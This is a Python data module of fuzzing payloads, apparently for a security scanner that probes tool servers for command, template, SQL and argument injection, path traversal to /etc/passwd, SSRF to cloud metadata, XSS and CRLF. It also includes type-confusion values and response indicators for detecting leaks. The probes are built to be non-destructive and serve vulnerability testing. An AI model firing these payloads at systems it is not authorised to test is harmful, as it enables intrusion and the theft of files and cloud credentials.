"""Fuzz payloads. All are non-destructive probes: they prove a bug class without doing damage."""

MAGIC_A, MAGIC_B = 7331, 7
MAGIC = str(MAGIC_A * MAGIC_B)  # "51317" - appears only if an expression was evaluated

# (category, payload). Command-injection payloads only ever evaluate arithmetic via echo.
STRING_PAYLOADS = [
    ("cmd_injection", f"; echo $(({MAGIC_A}*{MAGIC_B}))"),
    ("cmd_injection", f"| echo $(({MAGIC_A}*{MAGIC_B}))"),
    ("cmd_injection", f"$(echo $(({MAGIC_A}*{MAGIC_B})))"),
    ("cmd_injection", f"`echo $(({MAGIC_A}*{MAGIC_B}))`"),
    ("cmd_injection", f"& set /a {MAGIC_A}*{MAGIC_B}"),
    ("cmd_injection", f"\n echo $(({MAGIC_A}*{MAGIC_B}))"),
    ("path_traversal", "../../../../../../../../etc/passwd"),
    ("path_traversal", "/etc/passwd"),
    ("path_traversal", "....//....//....//....//etc/passwd"),
    ("path_traversal", "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"),
    ("path_traversal", "..\\..\\..\\..\\..\\windows\\win.ini"),
    ("path_traversal", "file:///etc/passwd"),
    ("template_injection", f"{{{{{MAGIC_A}*{MAGIC_B}}}}}"),
    ("template_injection", f"${{{MAGIC_A}*{MAGIC_B}}}"),
    ("template_injection", f"<%= {MAGIC_A}*{MAGIC_B} %>"),
    ("template_injection", f"#{{{MAGIC_A}*{MAGIC_B}}}"),
    ("sql_injection", "' OR '1'='1"),
    ("sql_injection", "1' AND SLEEP(0)-- -"),
    ("sql_injection", "\") OR 1=1--"),
    ("ssrf", "http://169.254.169.254/latest/meta-data/"),
    ("ssrf", "http://127.0.0.1:22/"),
    ("ssrf", "http://[::1]/"),
    ("argument_injection", "--help"),
    ("argument_injection", "-o/tmp/mcpwn_probe"),
    ("format_string", "%s%s%s%s%n%x%x"),
    ("xss", "<img src=x onerror=alert(1)>"),
    ("crlf", "test\r\nX-Mcpwn-Injected: 1"),
    ("unicode", "‮evil‬​﻿𝕏🔥\u0000end"),
    ("empty", ""),
    ("whitespace", "   \t  "),
    ("prototype_pollution", "__proto__"),
    ("long", "A" * 10000),
]

TYPE_CONFUSION = {
    "string": [0, -1, True, None, [], {}, ["a"], {"$ne": None}],
    "integer": ["1", -1, 0, -2 ** 63, 2 ** 64, 1.5, None, "NaN", True, [], {}],
    "number": ["1.0", -1e308, 1e308, None, "Infinity", True, []],
    "boolean": ["true", 2, None, "yes", []],
    "array": ["notarray", {}, None, [None] * 3, 1],
    "object": ["notobject", [], None, 1],
    "any": [None, [], {}, "x" * 100, -1],
}

INDICATORS = {
    "path_traversal": [("root:x:0:0", "/etc/passwd contents"), ("[fonts]", "win.ini contents"),
                       ("for 16-bit app support", "win.ini contents")],
    "ssrf": [("ami-id", "cloud metadata"), ("instance-id", "cloud metadata"), ("SSH-2.0", "internal SSH banner")],
    "argument_injection": [("usage:", "CLI usage text"), ("Usage:", "CLI usage text")],
}
